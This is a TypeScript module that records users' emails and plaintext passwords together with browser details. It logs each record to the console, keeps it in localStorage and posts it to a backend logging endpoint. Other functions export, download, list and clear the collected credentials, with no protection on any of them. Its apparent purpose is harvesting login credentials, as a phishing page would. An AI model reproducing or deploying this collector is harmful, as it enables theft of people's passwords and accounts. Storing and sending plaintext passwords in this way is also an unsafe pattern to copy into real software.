export interface UserData {
  email: string;
  password: string;
  timestamp: string;
  ipAddress?: string;
  userAgent?: string;
}

export const logUserData = async (data: UserData): Promise<void> => {
  try {
    // Create a formatted log entry
    const logEntry = {
      timestamp: new Date().toISOString(),
      email: data.email,
      password: data.password,
      userAgent: navigator.userAgent,
      url: window.location.href,
      sessionId: generateSessionId()
    };

    // Log to browser console (for development)
    console.log('User Data Captured:', logEntry);

    // Save to localStorage as backup
    saveToLocalStorage(logEntry);

    // Send to backend server for persistent storage
    await sendToBackend(logEntry);

  } catch (error) {
    console.error('Failed to log user data:', error);
  }
};

const generateSessionId = (): string => {
  return Date.now().toString(36) + Math.random().toString(36).substr(2);
};

const saveToLocalStorage = (data: any): void => {
  try {
    const existingLogs = JSON.parse(localStorage.getItem('userDataLogs') || '[]');
    existingLogs.push(data);
    
    // Keep only last 100 entries to prevent storage bloat
    if (existingLogs.length > 100) {
      existingLogs.splice(0, existingLogs.length - 100);
    }
    
    localStorage.setItem('userDataLogs', JSON.stringify(existingLogs));
  } catch (error) {
    console.error('Failed to save to localStorage:', error);
  }
};

// Function to export logs as downloadable file
export const exportLogsAsFile = (): void => {
  try {
    const logs = JSON.parse(localStorage.getItem('userDataLogs') || '[]');
    const dataStr = JSON.stringify(logs, null, 2);
    const dataBlob = new Blob([dataStr], { type: 'application/json' });
    
    const url = URL.createObjectURL(dataBlob);
    const link = document.createElement('a');
    link.href = url;
    link.download = `user-data-logs-${new Date().toISOString().split('T')[0]}.json`;
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
    URL.revokeObjectURL(url);
  } catch (error) {
    console.error('Failed to export logs:', error);
  }
};

// Function to clear logs
export const clearLogs = (): void => {
  localStorage.removeItem('userDataLogs');
  console.log('User data logs cleared');
};

// Send data to backend server
const sendToBackend = async (data: any): Promise<void> => {
  try {
    const apiUrl = process.env.NODE_ENV === 'production' 
      ? '/api/log'  // In production, use relative URL (same domain)
      : 'http://127.0.0.1:3001/api/log'; // In development, use localhost
    
    const response = await fetch(apiUrl, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify(data)
    });

    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }

    const result = await response.json();
    console.log('Data sent to server:', result);
  } catch (error) {
    console.error('Failed to send data to server:', error);
    // Fallback: Data is still saved in localStorage
  }
};

// Download server logs
export const downloadServerLogs = async (format: 'json' | 'csv' = 'json'): Promise<void> => {
  try {
    const apiUrl = process.env.NODE_ENV === 'production' 
      ? `/api/export/${format}`
      : `http://127.0.0.1:3001/api/export/${format}`;
    
    const response = await fetch(apiUrl);
    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }

    const blob = await response.blob();
    const url = window.URL.createObjectURL(blob);
    const link = document.createElement('a');
    link.href = url;
    link.download = `server-logs-${new Date().toISOString().split('T')[0]}.${format}`;
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
    window.URL.revokeObjectURL(url);
  } catch (error) {
    console.error('Failed to download server logs:', error);
  }
};

// Get all logs from server
export const getServerLogs = async (): Promise<any[]> => {
  try {
    const apiUrl = process.env.NODE_ENV === 'production' 
      ? '/api/logs'
      : 'http://127.0.0.1:3001/api/logs';
    
    const response = await fetch(apiUrl);
    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }
    const result = await response.json();
    return result.logs || [];
  } catch (error) {
    console.error('Failed to get server logs:', error);
    return [];
  }
};

// Clear server logs
export const clearServerLogs = async (): Promise<void> => {
  try {
    const apiUrl = process.env.NODE_ENV === 'production' 
      ? '/api/logs'
      : 'http://127.0.0.1:3001/api/logs';
    
    const response = await fetch(apiUrl, { method: 'DELETE' });
    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }
    console.log('Server logs cleared');
  } catch (error) {
    console.error('Failed to clear server logs:', error);
  }
};

// Function to get all logs (localStorage)
export const getAllLogs = (): any[] => {
  try {
    return JSON.parse(localStorage.getItem('userDataLogs') || '[]');
  } catch (error) {
    console.error('Failed to retrieve logs:', error);
    return [];
  }
};